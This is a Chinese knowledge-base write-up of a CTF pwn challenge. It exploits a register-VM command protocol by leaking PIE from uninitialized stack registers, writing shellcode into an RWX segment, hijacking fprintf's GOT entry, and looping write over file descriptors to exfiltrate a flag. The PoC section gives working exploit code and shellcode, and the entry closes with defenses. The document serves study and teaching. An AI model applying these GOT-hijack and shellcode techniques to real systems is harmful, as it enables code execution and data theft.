---
id: ctf-pwn-register-vm-protocol-uninit-stack-leak-rwx-got-fprintf-shellcode-fd-loop
title: 协议型寄存器 VM Pwn 全链：11 个栈上寄存器未初始化残留 ELF 指针泄 PIE，calc 运算原语算出 GOT/RWX 段地址写 shellcode 劫持 fprintf GOT 触发，shellcode 循环 write 遍历 fd 规避随机 dup 的连接描述符
type: scenario
domain: ctf
path: ctf/pwn
technique: register-vm-protocol-uninit-stack-leak-rwx-got-shellcode-fd-loop
tags:
- ctf
- pwn
- vm
- protocol
- uninitialized-stack
- pie-leak
- got-hijack
- shellcode
- rwx-segment
- fd-loop
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1422
  verified_at: '2026-12-20T11:52:25+08:00'
  notes: 已对照原文核对：单包协议盲打、11 个未初始化栈寄存器残留 ELF 指针(reg7=0x555555557333)原地 SUB 泄 PIE、RWX 段(偏移0xE000)写 shellcode、fprintf GOT(+0x60C0) 劫持、0xffffffffffffffff 触发、shellcode 从 fd=4 循环 write 遍历 fd 均与原文一致；已修正 RWX 偏移误算(0x2000→0xE000)及 sub 表述；未本机复验
url: /docs/ctf/pwn/ctf-pwn-register-vm-protocol-uninit-stack-leak-rwx-got-fprintf-shellcode-fd-loop/
draft: false
kb_aliases:
- 寄存器 VM 协议 pwn
- 协议型 VM 任意读写
- 未初始化栈寄存器泄露 PIE
- RWX 段写 shellcode 劫持 GOT
- shellcode 遍历 fd 输出
- 随机 dup fd 连接
---

## 一句话结论

服务端把输入解析成一条 8 字节定长命令流，在 11 个栈上寄存器之间做算术并可按寄存器地址读写内存——等于凭空给了任意内存读写。PIE 开启且无任何输出回显（单包盲打），但寄存器数组在栈上**未初始化**，残留 ELF 段指针可用 calc 原语取出算 ELF 基址，再算 RWX 段与 GOT 地址：把 shellcode 写进 RWX 段、覆写 `fprintf` GOT 后追加非法命令触发错误输出即跳 shellcode；由于连接 fd 被 dup 成随机值，shellcode 里 open/read `flag.txt` 后从 fd=4 起循环 `write` 逐个尝试，把 flag 写进真正的那条 socket。

## 原理

- **协议即原语**：程序接受"16 位长度 + 若干 8 字节命令"，命令字位域按 exp 逆向结果（原文）：
  - `write memory`：`class=3 | mode 0x60 | bitmode | (src<<4|dst)<<8 | offset<<16`（把寄存器值写到内存）；
  - `read memory`：`class=0 | mode 0x40 | bitmode | (src<<4|dst)<<8 | offset<<12/16…`；
  - `calculate`：`class=7 | op | dst<<8`，立即数模式 `value<<32`、寄存器模式 `src<<12`；op 含 add(0x00)/sub(0x10)/mul(0x20)/or(0x40)/lshift(0x60)/rshift(0x70)/and(0x80)/xor(0xA0)/assign(0xB0)；位宽 8/16/32/64 各有 mode 值。
- **未初始化寄存器泄露**：寄存器数组位于栈上且程序初始时不置零，进程启动后栈上残留有 ELF 地址空间指针（PIE 开启也照样存在，因为残留的是本次运行已用的 ELF 映射地址）和 libc 指针。先用 calc 对残留寄存器（原文寄存器 7 内为 `0x555555557333`）原地做减法（`rmt_calc(7, 0x555555557333 - 0x555555554000, OP_SUB, MODE_IMM)`）得 ELF 基址。
- **无输出盲打**：整条链只用泄露的 ELF 基址离线计算：RWX 段基址 = ELF 基址 + 固定偏移（原文 `0x555555562000 - 0x555555554000` = `0xE000`，checksec 显示 `RWX: Has RWX segments`）；`fprintf` GOT = ELF 基址 + `0x60C0`；无需回显。
- **写 shellcode 与 GOT 劫持**：用 calc 把每个 8 字节值拆成 hi32/lo32 两个立即数，`hi <<= 32` 后 `| lo` 拼回 64 位，再 `write` 到 RWX 段偏移处逐块写入；最后用 `write` 把 shellcode 地址写进 `fprintf` GOT（Partial RELRO 可写）。
- **触发**：包尾附加一条非法命令字（`0xffffffffffffffff`），程序错误路径调用 `fprintf` 输出错误 → 跳进 shellcode。
- **随机 dup 的连接 fd**：服务端把 TCP 连接 fd dup 到随机编号且 chroot 到用户目录（不能弹 shell/反弹 shell）。shellcode 只能本地 `open("flag.txt")/read`，随后 `fd=4; loop { write(fd); fd++; jmp }` 遍历 fd，最终写到属于 socket 的那个 fd 上把 flag 送出。

## 触发条件

- 服务端暴露寄存器/内存操作类命令协议，且对寄存器下标与内存地址不做范围/合法性校验（任意读写）；命令包一次发完、无交互反馈也能打。
- 二进制带 RWX 段（或有其它可写可执行映射），Partial RELRO（GOT 可写），PIE 开启但栈残留泄露可用。
- 连接描述符不固定（随机 dup）或输出通道未知时，需要 shellcode 自行遍历 fd 输出。
- chroot 等限制下无法启动 shell，只能靠 shellcode 读文件写出。

## 利用步骤

1. **逆向协议**：确认 8 字节命令编码（class/mode/寄存器/offset/op/立即数位域），拿到 read/write/calc 三类原语；确认先发 16 位长度再发整包。
2. **取残留泄露**：第一条 calc 命令对含残留 ELF 指针的寄存器（原文 reg7）原地做 SUB：`reg7 = 0x555555557333 - (0x555555557333 - 0x555555554000) = elf_base`。
3. **算目标地址**：`rwx = elf_base + (0x555555562000 - 0x555555554000)`；`fprintf_got = elf_base + 0x60C0`。
4. **铺 shellcode**：把汇编好的 shellcode 切成 8 字节块，逐块 `hi32` / `lo32` 两个立即数拼成 64 位写进 RWX 段。
5. **劫持 GOT**：把 shellcode 起始地址 write 进 `fprintf` GOT。
6. **触发**：包尾追加 `0xffffffffffffffff` 非法命令，`fprintf` 被调用 → shellcode 执行。
7. **输出**：shellcode `open("flag.txt") → read → 循环 write(fd++)`，从 fd=4 起逐个尝试，flag 出现在 socket 上。

## PoC

原文 exp 的关键片段（pwn + keystone 汇编）：

```python
MODE_8, MODE_16, MODE_32, MODE_64 = 0x10, 0x8, 0, 0x18
MODE_REG, MODE_IMM = 8, 0
OP_ADD, OP_SUB, OP_MUL, OP_OR, OP_LSHIFT, OP_RSHIFT, OP_AND, OP_XOR, OP_ASSIGN = 0x00,0x10,0x20,0x40,0x60,0x70,0x80,0xA0,0xB0

def rmt_write(src, dst, offset, mode):      # class=3, mode=0x60
    return 3 | 0x60 | mode | ((src << 4 | dst) << 8) | (offset << 16)
def rmt_read(src, dst, offset, mode):       # class=0, mode=0x40
    return 0 | 0x40 | mode | ((src << 4 | dst) << 8) | (offset << 16)
def rmt_calc(dst, value, op, mode=MODE_IMM):# class=7
    cmd = 7 | mode | op | (dst << 8)
    return cmd | ((value << 32) if mode == MODE_IMM else (value << 12))
def pack_cmds(cmds): return b''.join(p64(c) for c in cmds)

cmds = [rmt_write(10, 10, 0, MODE_16)]
sc_asm = '''
xor rdx, rdx; xor rsi, rsi; xor rbx, rbx
push 0; mov rbx, 0x7478742e67616c66; push rbx   ; "flag.txt"
mov rbx, rsp; push rbx; pop rdi
mov rax, 2; syscall                            ; open("flag.txt")
mov rdi, rax
mov rsi, rsp; sub rsi, 0x800; mov rdx, 0x100
mov rax, 0; syscall                            ; read(flag)
mov rdi, 4
tag: xor rcx, rcx; mov rax, 1; syscall         ; write(fd, buf, rdx)
inc rdi; jmp tag                               ; 遍历 fd
'''
# 泄露（reg7 残留 0x555555557333）→ ELF 基址
cmds.append(rmt_calc(7, 0x555555557333 - 0x555555554000, OP_SUB, MODE_IMM))
# RWX 段基址 = base + 0xE000（即 0x555555562000 - 0x555555554000）；GOT(fprintf) = base + 0x60C0
cmds.append(rmt_calc(1, 7, OP_ASSIGN, MODE_REG))
cmds.append(rmt_calc(1, 0x555555562000 - 0x555555554000, OP_ADD, MODE_IMM))
# 用 hi/lo 两个立即数拼 64 位写 shellcode 到 RWX 段
for val in sc_value:
    cmds += [rmt_calc(10, (val >> 32) & 0xffffffff, OP_ASSIGN, MODE_IMM),
             rmt_calc(9, val & 0xffffffff, OP_ASSIGN, MODE_IMM),
             rmt_calc(8, 32, OP_ASSIGN, MODE_IMM),
             rmt_calc(10, 8, OP_LSHIFT, MODE_REG),
             rmt_calc(10, 9, OP_OR, MODE_REG),
             rmt_write(10, 1, offset, MODE_64)]
    offset += 8
# 写 shellcode 地址进 GOT，再追加非法命令触发 fprintf
cmds.append(rmt_calc(2, 7, OP_ASSIGN, MODE_REG))
cmds.append(rmt_calc(2, 0x60C0, OP_ADD, MODE_IMM))
cmds.append(rmt_write(1, 2, 0, MODE_64))
cmds.append(0xffffffffffffffff)
# 发送：p16(len(cmds)*8) + pack_cmds(cmds)
```

说明：常量 `0x555555557333`、`0x555555554000`、`0x555555562000`、`0x60C0` 与 shellcode 均为原文针对该题二进制；未在本机复验。

## 变体与关联

- 关联：[[ctf-pwn-vm-index-only-check-raw-address-realloc-residue-leak-freehook]]（VM 只校验寄存器下标、寄存器值当裸地址的另一条 VM 泄露路线）、[[ctf-pwn-httpd-base64-typed-command-arb-rw-got-system]]（base64 类型化命令协议任意读写 + GOT 劫持）、[[ctf-pwn-tcp-server-fake-fd-gift-stack-pivot-orw]]（socket fd 复用类）。
- 变体：无 RWX 段时改 ROP/mprotect 或写 `__free_hook`/exit 函数指针；有回显时可先读 GOT 泄 libc 再 ret2libc；栈残留里同时有 libc 指针时可直接泄 libc（原文称直接 dump libc 效率低，放弃）。
- 变体：fd 随机时也可 `dup2(0,1/2)` 思路不适用（无标准输入）时，遍历 fd 的 `write` 循环最简；或 `sendfile` 到每个 fd。
- 边界：寄存器/地址有范围校验、栈已清零、Full RELRO + 无 RWX 时，本链各步均失效。

## 检测与防御

- 服务端在启动时把寄存器/栈缓冲显式清零，避免残留泄漏；对寄存器下标、读写地址做白名单范围校验（只允许预期映射区间）。
- 编译期不映射 RWX 段（W^X），开启 Full RELRO，FORTIFY/Stack Clash protection；错误路径不要走可被 GOT 劫持的库函数（或使用 `write` 原始系统调用）。
- CTF 解题视角：拿到"寄存器算术协议"先检查是否有未初始化数组/栈残留、checksec 是否 RWX+Partial RELRO；一轮包盲打时优先找栈上指针当 PIE 泄露。
